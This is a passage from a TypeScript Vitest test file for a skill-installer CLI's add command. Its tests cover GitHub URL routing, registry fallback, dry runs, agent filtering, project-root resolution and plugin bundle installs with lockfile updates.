      expect(err.mock.calls.flat().join(" ")).toContain("Refusing skill folder");
      expect(process.exitCode).toBe(1);
    } finally {
      process.exitCode = prior;
      err.mockRestore();
    }
  });

  // TC-021: GitHub URL with .git suffix stripped
  it("GitHub URL with .git suffix strips it before routing", async () => {
    mockDiscoverSkills.mockResolvedValue([
      { name: "repo", path: "SKILL.md", rawUrl: "https://raw.githubusercontent.com/owner/repo/main/SKILL.md" },
    ]);

    await addCommand("https://github.com/owner/repo.git", {});

    expect(mockDiscoverSkills).toHaveBeenCalledWith("owner", "repo", expect.objectContaining({ onRefused: expect.any(Function) }));
  });

  // F1: tree deep link installs ONLY the referenced skill, not the whole repo
  it("GitHub tree URL with skill path installs only that skill (no discovery)", async () => {
    await addCommand("https://github.com/owner/repo/tree/main/skills/git-bisect-detective", {});

    expect(mockDiscoverSkills).not.toHaveBeenCalled();
    expect(globalThis.fetch).toHaveBeenCalledWith(
      `https://raw.githubusercontent.com/owner/repo/${HEAD_SHA}/skills/git-bisect-detective/SKILL.md`,
      expect.anything(),
    );
    const lockArg = mockWriteLockfile.mock.calls[0][0];
    expect(Object.keys(lockArg.skills)).toEqual(["git-bisect-detective"]);
  });

  // F1: blob deep link to SKILL.md installs that single skill
  it("GitHub blob URL ending in SKILL.md installs only that skill", async () => {
    await addCommand("https://github.com/owner/repo/blob/main/skills/my-skill/SKILL.md", {});

    expect(mockDiscoverSkills).not.toHaveBeenCalled();
    expect(globalThis.fetch).toHaveBeenCalledWith(
      `https://raw.githubusercontent.com/owner/repo/${HEAD_SHA}/skills/my-skill/SKILL.md`,
      expect.anything(),
    );
    const lockArg = mockWriteLockfile.mock.calls[0][0];
    expect(Object.keys(lockArg.skills)).toEqual(["my-skill"]);
  });

  // F1: branch in the deep link is preserved (not replaced by default branch)
  it("deep GitHub URL preserves its branch for fetch and lockfile", async () => {
    await addCommand("https://github.com/owner/repo/tree/develop/skills/my-skill", {});

    expect(globalThis.fetch).toHaveBeenCalledWith(
      `https://raw.githubusercontent.com/owner/repo/${HEAD_SHA}/skills/my-skill/SKILL.md`,
      expect.anything(),
    );
    const lockArg = mockWriteLockfile.mock.calls[0][0];
    expect(lockArg.skills["my-skill"].sourceBranch).toBe("develop");
  });

  // F1: bare repo URL keeps whole-repo discovery behavior
  it("bare GitHub URL still routes to whole-repo discovery", async () => {
    mockDiscoverSkills.mockResolvedValue([
      { name: "repo", path: "SKILL.md", rawUrl: "https://raw.githubusercontent.com/owner/repo/main/SKILL.md" },
    ]);

    await addCommand("https://github.com/owner/repo", {});

    expect(mockDiscoverSkills).toHaveBeenCalledWith("owner", "repo", expect.objectContaining({ onRefused: expect.any(Function) }));
  });

  // TC-022: No source provided exits with error
  it("exits with error when source is undefined and no flags set", async () => {
    const mockExit = vi.spyOn(process, "exit").mockImplementation(() => {
      throw new Error("process.exit");
    });

    await expect(
      addCommand(undefined, {}),
    ).rejects.toThrow("process.exit");

    expect(mockExit).toHaveBeenCalledWith(1);
    mockExit.mockRestore();
  });

  // TC-023: 3-part format with --copy uses copy installer
  it("3-part format with --copy flag uses installCopy", async () => {
    await addCommand("owner/repo/my-skill", { copy: true });

    expect(mockInstallCopy).toHaveBeenCalled();
    expect(mockInstallSymlink).not.toHaveBeenCalled();
  });

  // TC-024: 3-part format with --global installs globally
  it("3-part format with --global flag passes global option", async () => {
    await addCommand("owner/repo/my-skill", { global: true });

    expect(mockInstallSymlink).toHaveBeenCalled();
    const installArgs = mockInstallSymlink.mock.calls[0];
    // installSymlink(skillName, content, agents, { global, projectRoot })
    expect(installArgs[3]).toEqual(expect.objectContaining({ global: true }));
  });

  // TC-025: 2-part + --skill is equivalent to 3-part format
  it("2-part with --skill fetches same URL as 3-part format", async () => {
    const expectedUrl = `https://raw.githubusercontent.com/owner/repo/${HEAD_SHA}/skills/specific/SKILL.md`;

    // 2-part with --skill flag
    await addCommand("owner/repo", { skill: "specific" });
    expect(globalThis.fetch).toHaveBeenCalledWith(expectedUrl, expect.anything());

    // Reset fetch mock
    (globalThis.fetch as ReturnType<typeof vi.fn>).mockClear();
    vi.clearAllMocks();
    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    mockCheckPlatformSecurity.mockResolvedValue(PLATFORM_PASS);
    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockCheckRepoExists.mockResolvedValue(true);
    mockDiscoverSkills.mockResolvedValue([]);
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });

    // 3-part format
    await addCommand("owner/repo/specific", {});
    expect(globalThis.fetch).toHaveBeenCalledWith(expectedUrl, expect.anything());
  });

  // TC-026: 3-part format shows repo-not-found error when repo does not exist
  it("3-part format shows repo-not-found error when repo does not exist", async () => {
    mockCheckRepoExists.mockResolvedValue(false);
    const mockExit = vi.spyOn(process, "exit").mockImplementation((() => {}) as () => never);

    await addCommand("nonexistent-owner/nonexistent-repo/my-skill", {});

    expect(mockExit).toHaveBeenCalledWith(1);
    const errorOutput = (console.error as ReturnType<typeof vi.fn>).mock.calls
      .map((c: unknown[]) => String(c[0]))
      .join("\n");
    expect(errorOutput).toContain("does not exist on GitHub");
    expect(errorOutput).toContain("vskill install my-skill");
    mockExit.mockRestore();
  });

  // TC-027: 2-part with --skill and non-existent repo shows repo-not-found error
  it("2-part with --skill shows repo-not-found error when repo does not exist", async () => {
    mockCheckRepoExists.mockResolvedValue(false);
    const mockExit = vi.spyOn(process, "exit").mockImplementation((() => {}) as () => never);

    await addCommand("owner/nonexistent", { skill: "my-skill" });

    expect(mockExit).toHaveBeenCalledWith(1);
    const errorOutput = (console.error as ReturnType<typeof vi.fn>).mock.calls
      .map((c: unknown[]) => String(c[0]))
      .join("\n");
    expect(errorOutput).toContain("does not exist on GitHub");
    mockExit.mockRestore();
  });

  // TC-028: 3-part format uses discovery to find skill in plugins/ path
  it("3-part format uses discovery when skill is in plugins/ path", async () => {
    mockDiscoverSkills.mockResolvedValue([
      {
        name: "scout",
        path: "plugins/skills/skills/scout/SKILL.md",
        rawUrl: "https://raw.githubusercontent.com/anton-abyzov/vskill/main/plugins/skills/skills/scout/SKILL.md",
      },
    ]);

    await addCommand("anton-abyzov/vskill/scout", {});

    expect(mockDiscoverSkills).toHaveBeenCalledWith("anton-abyzov", "vskill", expect.objectContaining({ descriptions: false }));
    expect(globalThis.fetch).toHaveBeenCalledWith(
      `https://raw.githubusercontent.com/anton-abyzov/vskill/${HEAD_SHA}/plugins/skills/skills/scout/SKILL.md`,
      expect.anything(),
    );
  });

  // TC-029: 3-part format falls back to hardcoded path when discovery finds no match
  it("3-part format falls back to skills/<skill>/SKILL.md when discovery finds no match", async () => {
    mockDiscoverSkills.mockResolvedValue([
      { name: "other-skill", path: "skills/other-skill/SKILL.md", rawUrl: "https://raw.githubusercontent.com/owner/repo/main/skills/other-skill/SKILL.md" },
    ]);

    await addCommand("owner/repo/my-skill", {});

    expect(mockDiscoverSkills).toHaveBeenCalledWith("owner", "repo", expect.objectContaining({ descriptions: false }));
    expect(globalThis.fetch).toHaveBeenCalledWith(
      `https://raw.githubusercontent.com/owner/repo/${HEAD_SHA}/skills/my-skill/SKILL.md`,
      expect.anything(),
    );
  });

  // TC-030: 3-part format falls back when discovery returns empty array
  it("3-part format falls back to hardcoded path when discovery returns empty array", async () => {
    mockDiscoverSkills.mockResolvedValue([]);

    await addCommand("owner/repo/my-skill", {});

    expect(mockDiscoverSkills).toHaveBeenCalledWith("owner", "repo", expect.objectContaining({ descriptions: false }));
    expect(globalThis.fetch).toHaveBeenCalledWith(
      `https://raw.githubusercontent.com/owner/repo/${HEAD_SHA}/skills/my-skill/SKILL.md`,
      expect.anything(),
    );
  });
});

// ---------------------------------------------------------------------------
// Registry install (installFromRegistry) — no slash in source
// ---------------------------------------------------------------------------

describe("addCommand registry install (no slash in source)", () => {
  // 1996: plugin, local and registry installs settle even without review
  // findings; these tests are about copying, so the bundle is inert.
  beforeEach(() => mockBundleFacts.mockReturnValue(INERT_FACTS));
  beforeEach(() => {
    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });
  });

  it("installs a skill when registry returns content", async () => {
    mockGetSkill.mockResolvedValue({
      name: "my-skill",
      author: "alice",
      tier: "VERIFIED",
      score: 90,
      version: "1.0.0",
      sha: "",
      description: "A skill",
      content: "# My Skill\nDoes great things.",
      installs: 5,
      updatedAt: "2026-01-01T00:00:00Z",
    });

    await addCommand("my-skill", {});

    expect(mockGetSkill).toHaveBeenCalledWith("my-skill");
    expect(mockRunTier1Scan).toHaveBeenCalledWith("# My Skill\nDoes great things.");
    expect(mockWriteFileSync).toHaveBeenCalledWith(
      expect.stringContaining("my-skill"),
      expect.stringContaining("name: my-skill"),
      "utf-8"
    );
    expect(mockWriteLockfile).toHaveBeenCalledWith(
      expect.objectContaining({
        skills: expect.objectContaining({
          "my-skill": expect.objectContaining({ source: "registry:my-skill" }),
        }),
      }),
      expect.any(String),
    );
  });

  it("0894: --dry-run writes no skill file and no lockfile", async () => {
    mockGetSkill.mockResolvedValue({
      name: "my-skill", author: "alice", tier: "VERIFIED", score: 90, version: "1.0.0", sha: "",
      description: "A skill", content: "# My Skill", installs: 5, updatedAt: "2026-01-01T00:00:00Z",
    });

    await addCommand("my-skill", { dryRun: true });

    expect(mockMkdirSync).not.toHaveBeenCalled();
    expect(mockWriteFileSync).not.toHaveBeenCalled();
    expect(mockWriteLockfile).not.toHaveBeenCalled();
    expect((console.log as ReturnType<typeof vi.fn>).mock.calls.flat().join("\n")).toContain("Nothing was written");
  });

  it("0894: shared readers (Cursor + Codex) get one copy in .agents/skills, none in .cursor/skills", async () => {
    mockGetSkill.mockResolvedValue({
      name: "my-skill", author: "alice", tier: "VERIFIED", score: 90, version: "1.0.0", sha: "",
      description: "A skill", content: "# My Skill", installs: 5, updatedAt: "2026-01-01T00:00:00Z",
    });
    const shared = { project: true, global: true };
    mockDetectInstalledAgents.mockResolvedValue([
      makeAgent({ id: "cursor", displayName: "Cursor", localSkillsDir: ".cursor/skills", globalSkillsDir: "~/.cursor/skills", readsSharedSkills: shared }),
      makeAgent({ id: "codex", displayName: "Codex CLI", localSkillsDir: ".agents/skills", globalSkillsDir: "~/.agents/skills", readsSharedSkills: shared }),
    ]);

    await addCommand("my-skill", {});

    const written = mockWriteFileSync.mock.calls
      .map((c: unknown[]) => c[0] as string)
      .filter((p) => p.endsWith("SKILL.md"));
    expect(written).toEqual([`${process.cwd()}/.agents/skills/my-skill/SKILL.md`]);
  });

  it("exits with error when skill is not in registry", async () => {
    mockGetSkill.mockRejectedValue(new Error("API request failed: 404 Not Found"));
    const mockExit = vi.spyOn(process, "exit").mockImplementation((() => {}) as () => never);

    await addCommand("nonexistent-skill", {});

    expect(mockExit).toHaveBeenCalledWith(1);
    mockExit.mockRestore();
  });

  it("falls back to GitHub install via repoUrl when content is missing", async () => {
    mockGetSkill.mockResolvedValue({
      name: "remotion-dev-skills-remotion",
      author: "remotion-dev",
      tier: "VERIFIED",
      score: 100,
      version: "1.0.0",
      sha: "",
      description: "Remotion skill",
      content: undefined,
      installs: 0,
      updatedAt: "2026-02-20T00:00:00Z",
      repoUrl: "https://github.com/remotion-dev/skills",
    });

    // After fallback, addCommand calls discoverSkills("remotion-dev", "skills")
    mockDiscoverSkills.mockResolvedValue([
      { name: "remotion", path: "skills/remotion/SKILL.md", rawUrl: "https://raw.githubusercontent.com/remotion-dev/skills/main/skills/remotion/SKILL.md" },
    ]);
    // Then fetches the skill content from GitHub
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Remotion skill content",
    }) as unknown as typeof fetch;

    await addCommand("remotion-dev-skills-remotion", {});

    expect(mockDiscoverSkills).toHaveBeenCalledWith("remotion-dev", "skills", expect.objectContaining({ onRefused: expect.any(Function) }));
    // installOneGitHubSkill now uses canonical installer
    expect(mockInstallSymlink).toHaveBeenCalled();
  });

  it("never guesses a repository when the registry names none", async () => {
    mockGetSkill.mockResolvedValue({
      name: "some-skill",
      author: "bob",
      tier: "VERIFIED",
      score: 50,
      version: "0.1.0",
      sha: "",
      description: "",
      content: undefined,
      installs: 0,
      updatedAt: "2026-01-01T00:00:00Z",
    });
    mockDiscoverSkills.mockClear();
    const mockExit = vi.spyOn(process, "exit").mockImplementation((() => {}) as () => never);

    await addCommand("some-skill", {});

    expect(mockExit).toHaveBeenCalledWith(1);
    expect(mockDiscoverSkills).not.toHaveBeenCalled();
    mockExit.mockRestore();
  });

  it("exits when no content, no repoUrl, and no author", async () => {
    mockGetSkill.mockResolvedValue({
      name: "",
      author: "",
      tier: "VERIFIED",
      score: 0,
      version: "0.0.0",
      sha: "",
      description: "",
      content: undefined,
      installs: 0,
      updatedAt: "",
    });
    const mockExit = vi.spyOn(process, "exit").mockImplementation((() => {}) as () => never);

    await addCommand("mystery-skill", {});

    expect(mockExit).toHaveBeenCalledWith(1);
    mockExit.mockRestore();
  });
});

// ---------------------------------------------------------------------------
// T-012 through T-015: Smart project root and agent filter integration
// ---------------------------------------------------------------------------

describe("addCommand smart project root resolution", () => {
  const originalFetch = globalThis.fetch;

  beforeEach(() => {
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Skill content",
    }) as unknown as typeof fetch;

    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });
  });

  afterEach(() => {
    globalThis.fetch = originalFetch;
  });

  // TC-012: Project scope always uses process.cwd() — no walk-up
  it("installs skill relative to process.cwd() regardless of findProjectRoot result", async () => {
    const cwd = "/home/user/project/subdir";
    const cwdSpy = vi.spyOn(process, "cwd").mockReturnValue(cwd);
    mockFindProjectRoot.mockReturnValue("/home/user/project");

    await addCommand("owner/safe-repo", {});

    expect(mockInstallSymlink).toHaveBeenCalled();
    const callArgs = mockInstallSymlink.mock.calls[0];
    expect(callArgs[3].projectRoot).toBe(cwd);

    cwdSpy.mockRestore();
  });
});

describe("addCommand --agent filter", () => {
  const originalFetch = globalThis.fetch;

  beforeEach(() => {
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Skill content",
    }) as unknown as typeof fetch;

    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });
  });

  afterEach(() => {
    globalThis.fetch = originalFetch;
  });

  // TC-014: --agent filters to specific agent
  it("installs only to the filtered agent when --agent is provided", async () => {
    const claude = makeAgent({ id: "claude-code", displayName: "Claude Code" });
    const cursor = makeAgent({
      id: "cursor",
      displayName: "Cursor",
      localSkillsDir: ".cursor/skills",
      globalSkillsDir: "~/.cursor/skills",
    });

    mockDetectInstalledAgents.mockResolvedValue([claude, cursor]);
    // filterAgents returns only claude when agent=["claude-code"]
    mockFilterAgents.mockReturnValue([claude]);

    await addCommand("owner/safe-repo", { agent: ["claude-code"] });

    // filterAgents should have been called with both agents and the filter
    expect(mockFilterAgents).toHaveBeenCalledWith(
      [claude, cursor],
      ["claude-code"],
    );

    // Canonical installer called with only the filtered agent
    expect(mockInstallSymlink).toHaveBeenCalled();
    const agents = mockInstallSymlink.mock.calls[0][2]; // 3rd arg = agents array
    expect(agents).toHaveLength(1);
    expect(agents[0].id).toBe("claude-code");
  });

  it("--dry-run on a single skill writes nothing (0894)", async () => {
    const claude = makeAgent({ id: "claude-code", displayName: "Claude Code" });
    mockDetectInstalledAgents.mockResolvedValue([claude]);
    mockFilterAgents.mockReturnValue([claude]);
    const log = vi.spyOn(console, "log").mockImplementation(() => {});

    await addCommand("owner/safe-repo", { skill: "my-skill", dryRun: true });

    expect(mockInstallSymlink).not.toHaveBeenCalled();
    expect(mockWriteLockfile).not.toHaveBeenCalled();
    // 0894 review: a dry run must not download the skill folder either.
    expect(mockPrepareGitHubSkillBundle).not.toHaveBeenCalled();
    expect(log.mock.calls.flat().join(" ")).toContain("Nothing was written");
    log.mockRestore();
  });

  // TC-015: --agent with invalid ID shows error
  it("exits with error when --agent specifies unknown ID", async () => {
    const claude = makeAgent();
    mockDetectInstalledAgents.mockResolvedValue([claude]);
    mockFilterAgents.mockImplementation(() => {
      throw new Error("Unknown agent(s): nonexistent. Available: claude-code");
    });
    const mockExit = vi.spyOn(process, "exit").mockImplementation((() => {}) as () => never);
    const mockConsoleError = vi.spyOn(console, "error").mockImplementation(() => {});

    await addCommand("owner/safe-repo", { agent: ["nonexistent"] });

    expect(mockExit).toHaveBeenCalledWith(1);
    // Should NOT have written any files
    expect(mockWriteFileSync).not.toHaveBeenCalled();

    mockExit.mockRestore();
    mockConsoleError.mockRestore();
  });
});

// ---------------------------------------------------------------------------
// TC-016: Nested directory bug — running install from inside agent base dir
// ---------------------------------------------------------------------------

describe("addCommand nested directory fix (TC-016)", () => {
  const originalFetch = globalThis.fetch;

  beforeEach(() => {
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Skill content",
    }) as unknown as typeof fetch;

    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });
  });

  afterEach(() => {
    globalThis.fetch = originalFetch;
  });

  // TC-016a: cwd is agent base dir → canonical installer receives correct projectRoot
  it("does not create nested agent dir when projectRoot ends with agent base folder", async () => {
    // Simulate running `vskill install` from inside ~/.openclaw/
    const agentBaseDir = "/home/user/.openclaw";
    const cwdSpy = vi.spyOn(process, "cwd").mockReturnValue(agentBaseDir);
    mockFindProjectRoot.mockReturnValue(agentBaseDir);

    const openclaw = makeAgent({
      id: "openclaw",
      displayName: "OpenClaw",
      localSkillsDir: "skills",
      globalSkillsDir: "~/.openclaw/skills",
    });
    mockDetectInstalledAgents.mockResolvedValue([openclaw]);

    await addCommand("owner/safe-repo", {});

    // Canonical installer receives projectRoot = cwd (agentBaseDir)
    // With localSkillsDir: "skills", the resolved path is /home/user/.openclaw/skills (no double nesting)
    expect(mockInstallSymlink).toHaveBeenCalled();
    const installOpts = mockInstallSymlink.mock.calls[0][3];
    expect(installOpts.projectRoot).toBe(agentBaseDir);

    cwdSpy.mockRestore();
  });

  // TC-016b: --cwd flag uses process.cwd() directly as projectRoot
  it("does not create nested agent dir when --cwd and cwd is agent base dir", async () => {
    // Spy on process.cwd() to return the agent base dir
    const agentBaseDir = "/home/user/.openclaw";
    const cwdSpy = vi.spyOn(process, "cwd").mockReturnValue(agentBaseDir);

    const openclaw = makeAgent({
      id: "openclaw",
      displayName: "OpenClaw",
      localSkillsDir: "skills",
      globalSkillsDir: "~/.openclaw/skills",
    });
    mockDetectInstalledAgents.mockResolvedValue([openclaw]);

    await addCommand("owner/safe-repo", { cwd: true });

    // projectRoot should be process.cwd() directly
    expect(mockInstallSymlink).toHaveBeenCalled();
    const installOpts = mockInstallSymlink.mock.calls[0][3];
    expect(installOpts.projectRoot).toBe(agentBaseDir);

    cwdSpy.mockRestore();
  });
});

// ---------------------------------------------------------------------------
// --repo flag tests
// ---------------------------------------------------------------------------

describe("addCommand with --repo flag (remote plugin install)", () => {
  // 1996: plugin, local and registry installs settle even without review
  // findings; these tests are about copying, so the bundle is inert.
  beforeEach(() => mockBundleFacts.mockReturnValue(INERT_FACTS));
  const originalFetch = globalThis.fetch;

  afterEach(() => {
    globalThis.fetch = originalFetch;
  });

  const marketplaceJson = JSON.stringify({
    name: "vskill",
    version: "1.0.0",
    plugins: [
      { name: "frontend", source: "./plugins/frontend", version: "1.0.0" },
      { name: "backend", source: "./plugins/backend", version: "1.0.0" },
    ],
  });

  function setupHappyPath() {
    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockFindProjectRoot.mockReturnValue("/project");
    mockExistsSync.mockReturnValue(false);
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });

    // Mock fetch to respond differently based on URL
    globalThis.fetch = vi.fn().mockImplementation(async (url: string) => {
      // Marketplace manifest
      if (url.includes("marketplace.json")) {
        return { ok: true, text: async () => marketplaceJson, json: async () => JSON.parse(marketplaceJson) };
      }
      // GitHub Contents API: skills directory
      if (url.includes("/contents/plugins/frontend/skills")) {
        return {
          ok: true,
          json: async () => [
            { name: "nextjs", type: "dir" },
            { name: "react", type: "dir" },
          ],
        };
      }
      // GitHub Contents API: commands directory
      if (url.includes("/contents/plugins/frontend/commands")) {
        return {
          ok: true,
          json: async () => [
            { name: "scaffold.md", type: "file" },
          ],
        };
      }
      // Raw content: SKILL.md files
      if (url.includes("/skills/nextjs/SKILL.md")) {
        return { ok: true, text: async () => "# Next.js Skill\nFrontend framework" };
      }
      if (url.includes("/skills/react/SKILL.md")) {
        return { ok: true, text: async () => "# React Skill\nUI library" };
      }
      // Raw content: command files
      if (url.includes("/commands/scaffold.md")) {
        return { ok: true, text: async () => "# Scaffold\nGenerate project" };
      }
      return { ok: false };
    }) as unknown as typeof fetch;
  }

  it("installs skills and commands with plugin namespace prefix", async () => {
    setupHappyPath();

    await addCommand("ignored-source", { repo: "anton-abyzov/vskill", plugin: "frontend" });

    // Should have fetched marketplace + skills dir + commands dir + 3 content files = 6 calls
    expect(globalThis.fetch).toHaveBeenCalled();

    // Should write SKILL.md files under {plugin-name}/{skill-name}/SKILL.md
    const writeCalls = mockWriteFileSync.mock.calls as [string, string][];
    const skillPaths = writeCalls.filter(([p]) => p.includes("SKILL.md")).map(([p]) => p);
    expect(skillPaths.length).toBe(2);

    // Paths should contain frontend/nextjs/SKILL.md and frontend/react/SKILL.md
    expect(skillPaths.some(p => p.includes("/frontend/nextjs/SKILL.md"))).toBe(true);
    expect(skillPaths.some(p => p.includes("/frontend/react/SKILL.md"))).toBe(true);

    // Should also write the command file
    const cmdPaths = writeCalls.filter(([p]) => p.includes("scaffold.md")).map(([p]) => p);
    expect(cmdPaths.length).toBe(1);
    expect(cmdPaths[0]).toContain("/frontend/");
  });

  it("writes each skill's folder name as its frontmatter name, never plugin/skill", async () => {
    setupHappyPath();

    await addCommand("ignored-source", { repo: "anton-abyzov/vskill", plugin: "frontend" });

    const writeCalls = mockWriteFileSync.mock.calls as [string, string][];
    const nextjs = writeCalls.find(([p]) => p.endsWith("/frontend/nextjs/SKILL.md"))?.[1] ?? "";
    expect(nextjs).toMatch(/^---\nname: nextjs\n/);
    expect(nextjs).not.toContain("frontend/nextjs");
  });

  it("installs a plugin skill's whole folder (scripts/, references/) with --only-skills", async () => {
    setupHappyPath();
    mockPrepareGitHubSkillBundle.mockImplementation(async (args: { skillMdPath: string }) => ({
      ok: true,
      bundle: args.skillMdPath === "plugins/frontend/skills/nextjs/SKILL.md"
        ? {
            files: {
              "scripts/analyze.py": "#!/usr/bin/env python3\nprint('hi')\n",
              "references/stage-map.md": "# Stage map\n",
            },
            executables: ["scripts/analyze.py"],
            fileList: ["SKILL.md", "references/stage-map.md", "scripts/analyze.py"],
            skipped: [],
            totalBytes: 40,
          }
        : { files: {}, executables: [], fileList: ["SKILL.md"], skipped: [], totalBytes: 0 },
    }));

    await addCommand("ignored-source", { repo: "anton-abyzov/vskill", plugin: "frontend", onlySkills: "nextjs" });

    expect(mockPrepareGitHubSkillBundle).toHaveBeenCalledTimes(1);
    expect(mockPrepareGitHubSkillBundle.mock.calls[0][0]).toMatchObject({
      owner: "anton-abyzov",
      repo: "vskill",
      skillMdPath: "plugins/frontend/skills/nextjs/SKILL.md",
    });
    expect(mockWriteAgentFiles).toHaveBeenCalledTimes(1);
    const [dir, files, bundleOpts] = mockWriteAgentFiles.mock.calls[0] as [string, Record<string, string>, { executables: Set<string>; anyPath: boolean }];
    expect(dir).toMatch(/\/frontend\/nextjs$/);
    expect(Object.keys(files).sort()).toEqual(["references/stage-map.md", "scripts/analyze.py"]);
    expect(bundleOpts.anyPath).toBe(true);
    expect([...bundleOpts.executables]).toEqual(["scripts/analyze.py"]);

    const lock = mockWriteLockfile.mock.calls[0][0];
    expect(lock.skills.frontend.files).toEqual([
      "nextjs/SKILL.md",
      "nextjs/references/stage-map.md",
      "nextjs/scripts/analyze.py",
    ]);
  });

  it("refuses the plugin when a skill folder cannot be fetched", async () => {
    setupHappyPath();
    mockPrepareGitHubSkillBundle.mockResolvedValue({
      ok: false,
      verdict: "BUNDLE_ERROR",
      message: "Could not download 1 of 2 skill file(s): scripts/analyze.py (HTTP 500). Nothing was installed.",
    });
    const exitSpy = vi.spyOn(process, "exit").mockImplementation(() => { throw new Error("exit"); });
    try {
      await addCommand("ignored-source", { repo: "anton-abyzov/vskill", plugin: "frontend", onlySkills: "nextjs" });
    } catch { /* expected */ }
    exitSpy.mockRestore();

    const writeCalls = mockWriteFileSync.mock.calls as [string, string][];
    expect(writeCalls.some(([p]) => p.endsWith("SKILL.md"))).toBe(false);
    expect(mockWriteAgentFiles).not.toHaveBeenCalled();
    expect(mockWriteLockfile).not.toHaveBeenCalled();
  });

  it("builds skill paths without an empty segment for a root (\"./\") plugin source", async () => {
    setupHappyPath();
    const rootJson = JSON.stringify({ name: "solo", plugins: [{ name: "solo", source: "./", version: "1.0.0" }] });
    const urls: string[] = [];
    globalThis.fetch = vi.fn().mockImplementation(async (url: string) => {
      urls.push(url);
      if (url.includes("marketplace.json")) return { ok: true, text: async () => rootJson, json: async () => JSON.parse(rootJson) };
      if (url.split("?")[0].endsWith("/contents/skills")) return { ok: true, json: async () => [{ name: "tool", type: "dir" }] };
      if (url.endsWith("/skills/tool/SKILL.md")) return { ok: true, text: async () => "# Tool" };
      return { ok: false, status: 404 };
    }) as unknown as typeof fetch;

    await addCommand("ignored-source", { repo: "owner/solo", plugin: "solo" });

    expect(urls.some((u) => u.includes("//skills") || u.includes("//SKILL.md") || u.includes("//commands"))).toBe(false);
    expect(mockPrepareGitHubSkillBundle.mock.calls[0][0]).toMatchObject({ skillMdPath: "skills/tool/SKILL.md" });
  });

  it("passes the skill's files from the last install so removed upstream files are cleaned up", async () => {
    setupHappyPath();
    mockReadLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {
        frontend: {
          version: "1.0.0", sha: "x", tier: "VERIFIED", installedAt: "", source: "github:anton-abyzov/vskill#plugin:frontend",
          files: ["nextjs/SKILL.md", "nextjs/scripts/old.py", "react/SKILL.md", "react/references/r.md"],
        },
      },
      createdAt: "", updatedAt: "",
    });
    mockPrepareGitHubSkillBundle.mockResolvedValue({
      ok: true,
      bundle: { files: { "scripts/new.py": "print(1)\n" }, executables: [], fileList: ["SKILL.md", "scripts/new.py"], skipped: [], totalBytes: 9 },
    });

    await addCommand("ignored-source", { repo: "anton-abyzov/vskill", plugin: "frontend", onlySkills: "nextjs" });

    expect(mockWriteAgentFiles).toHaveBeenCalledTimes(1);
    expect(mockWriteAgentFiles.mock.calls[0][2]).toMatchObject({ previousFiles: ["scripts/old.py"] });
    mockReadLockfile.mockReturnValue(null);
  });

  it("never hands a plugin-named skill its filtered-out siblings' files", async () => {
    setupHappyPath();
    const json = JSON.stringify({ name: "x", plugins: [{ name: "kit", source: "./plugins/kit", version: "1.0.0" }] });
    globalThis.fetch = vi.fn().mockImplementation(async (url: string) => {
      if (url.includes("marketplace.json")) return { ok: true, text: async () => json, json: async () => JSON.parse(json) };
      if (url.split("?")[0].endsWith("/contents/plugins/kit/skills")) return { ok: true, json: async () => [{ name: "kit", type: "dir" }, { name: "react", type: "dir" }] };
      if (url.endsWith("/skills/kit/SKILL.md")) return { ok: true, text: async () => "# Kit" };
      return { ok: false, status: 404 };
    }) as unknown as typeof fetch;
    mockReadLockfile.mockReturnValue({
      version: 1, agents: [], createdAt: "", updatedAt: "",
      skills: { kit: { version: "1.0.0", sha: "x", tier: "VERIFIED", installedAt: "", source: "github:o/r#plugin:kit",
        files: ["SKILL.md", "notes/old.md", "react/SKILL.md", "react/references/r.md", "vue/SKILL.md", "vue/x.md"] } },
    });
    mockPrepareGitHubSkillBundle.mockResolvedValue({
      ok: true,
      bundle: { files: { "scripts/k.py": "x" }, executables: [], fileList: ["SKILL.md", "scripts/k.py"], skipped: [], totalBytes: 1 },
    });

    await addCommand("ignored-source", { repo: "o/r", plugin: "kit", onlySkills: "kit" });

    expect(mockWriteAgentFiles).toHaveBeenCalledTimes(1);
    expect(mockWriteAgentFiles.mock.calls[0][2]).toMatchObject({ previousFiles: ["notes/old.md"] });
    mockReadLockfile.mockReturnValue(null);
  });

  it("writes no lockfile when the only (shared) install base fails for every agent", async () => {
    setupHappyPath();
